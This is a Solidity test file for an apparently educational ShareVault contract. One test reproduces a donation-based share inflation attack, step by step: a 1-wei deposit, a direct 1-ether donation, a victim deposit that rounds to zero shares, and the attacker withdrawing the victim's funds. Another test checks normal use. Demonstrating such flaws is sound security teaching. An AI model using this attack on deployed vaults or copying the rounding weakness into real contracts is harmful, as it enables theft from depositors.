
// SPDX-License-Identifier: MIT
pragma solidity 0.8.24;

import "../src/ShareVault.sol";

interface Vm {
    function deal(address account, uint256 newBalance) external;
}

/// @notice Helper actor that interacts with the educational vault.
contract VaultActor {
    ShareVault public immutable vault;

    constructor(ShareVault _vault) {
        vault = _vault;
    }

    function deposit(uint256 assets) external {
        vault.deposit{value: assets}();
    }

    function donate(uint256 assets) external {
        (bool success, ) = address(vault).call{value: assets}("");
        require(success, "DONATION_FAILED");
    }

    function withdraw(
        uint256 sharesToBurn
    ) external returns (uint256) {
        return vault.withdraw(sharesToBurn);
    }

    receive() external payable {}
}

contract ShareVaultTest {
    address constant HEVM_ADDRESS =
        address(uint160(uint256(keccak256("hevm cheat code"))));

    Vm constant vm = Vm(HEVM_ADDRESS);

    /// @notice Reproduces a donation-based share inflation attack.
    function testDonationInflationAttackZeroesVictimShares() external {
        ShareVault vault = new ShareVault();

        VaultActor attacker = new VaultActor(vault);
        VaultActor victim = new VaultActor(vault);

        // Fund both actors with real native ETH balances in the test VM.
        vm.deal(address(attacker), 1 ether + 1 wei);
        vm.deal(address(victim), 1 ether);

        // 1. Attacker makes a minimal initial deposit.
        attacker.deposit(1 wei);

        require(
            vault.shares(address(attacker)) == 1,
            "ATTACKER_INITIAL_SHARES_INCORRECT"
        );

        // 2. Attacker donates ETH directly to manipulate share pricing.
        attacker.donate(1 ether);

        // 3. Victim deposits 1 ETH.
        // Due to integer division, the victim receives zero shares.
        victim.deposit(1 ether);

        require(
            vault.shares(address(victim)) == 0,
            "VICTIM_SHOULD_RECEIVE_ZERO_SHARES"
        );

        require(
            vault.totalSupply() == 1,
            "UNEXPECTED_TOTAL_SUPPLY"
        );

        require(
            vault.totalAssets() == 2 ether + 1 wei,
            "UNEXPECTED_TOTAL_ASSETS"
        );

        // 4. Attacker redeems their single share.
        uint256 assetsReceived = attacker.withdraw(1);

        // 5. Verify the financial outcome.
        require(
            assetsReceived == 2 ether + 1 wei,
            "UNEXPECTED_ATTACKER_WITHDRAWAL"
        );

        require(
            address(attacker).balance == 2 ether + 1 wei,
            "ATTACKER_FINAL_BALANCE_INCORRECT"
        );

        require(
            address(victim).balance == 0,
            "VICTIM_BALANCE_UNEXPECTED"
        );

        require(
            vault.totalAssets() == 0,
            "VAULT_SHOULD_BE_EMPTY"
        );

        require(
            vault.totalSupply() == 0,
            "TOTAL_SUPPLY_SHOULD_BE_ZERO"
        );
    }

    /// @notice Checks normal deposit and withdrawal behavior.
    function testNormalDepositAndWithdrawal() external {
        ShareVault vault = new ShareVault();
        VaultActor user = new VaultActor(vault);

        vm.deal(address(user), 1 ether);

        user.deposit(1 ether);

        require(
            vault.shares(address(user)) == 1 ether,
            "INCORRECT_SHARES"
        );

        uint256 assetsReceived = user.withdraw(1 ether);

        require(
            assetsReceived == 1 ether,
            "INCORRECT_WITHDRAWAL"
        );

        require(
            vault.totalAssets() == 0,
            "VAULT_NOT_EMPTY"
        );

        require(
            vault.totalSupply() == 0,
            "SHARES_NOT_BURNED"
        );
    }
}
